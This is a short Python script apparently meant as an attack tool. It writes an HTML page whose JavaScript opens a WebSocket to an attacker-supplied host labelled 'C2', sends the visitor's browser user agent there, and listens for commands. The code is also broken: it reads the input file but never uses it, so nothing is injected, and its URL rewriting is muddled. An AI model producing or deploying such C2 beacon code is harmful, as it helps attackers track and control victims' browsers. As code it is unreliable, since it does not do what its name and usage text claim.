import sys
import os
import random
import string

def generate_random_name(length=8):
    return ''.join(random.choices(string.ascii_letters + string.digits, k=length))

def inject_payload(input_file_path, target_url, output_file_path):
    # Read original file content
    with open(input_file_path, 'rb') as f:
        content = f.read()
    
    # Simple payload wrapper
    payload_content = f"""
    <html>
    <body>
    <script>
        const ws = new WebSocket('{target_url.replace('ws://', 'wss://' if 'https' in target_url else 'ws://').replace('https://', 'ws://').replace('http://', 'ws://')}');
        ws.onopen = () => {{
            console.log("Connected to C2");
            ws.send(JSON.stringify({{"type": "init", "os": navigator.userAgent}}));
        }};
        ws.onmessage = (event) => {{
            const data = JSON.parse(event.data);
            if (data.type === 'command') {{
                console.log("Executing:", data.command);
            }}
        }};
    </script>
    </body>
    </html>
    """
    
    with open(output_file_path, 'w') as f:
        f.write(payload_content)
        
    print(f"Injected payload saved to {output_file_path}")

if __name__ == "__main__":
    if len(sys.argv) != 4:
        print("Usage: python inject_payload.py <input_file> <target_url> <output_file>")
        sys.exit(1)
    
    input_file = sys.argv[1]
    target_url = sys.argv[2]
    output_file = sys.argv[3]
    
    inject_payload(input_file, target_url, output_file)
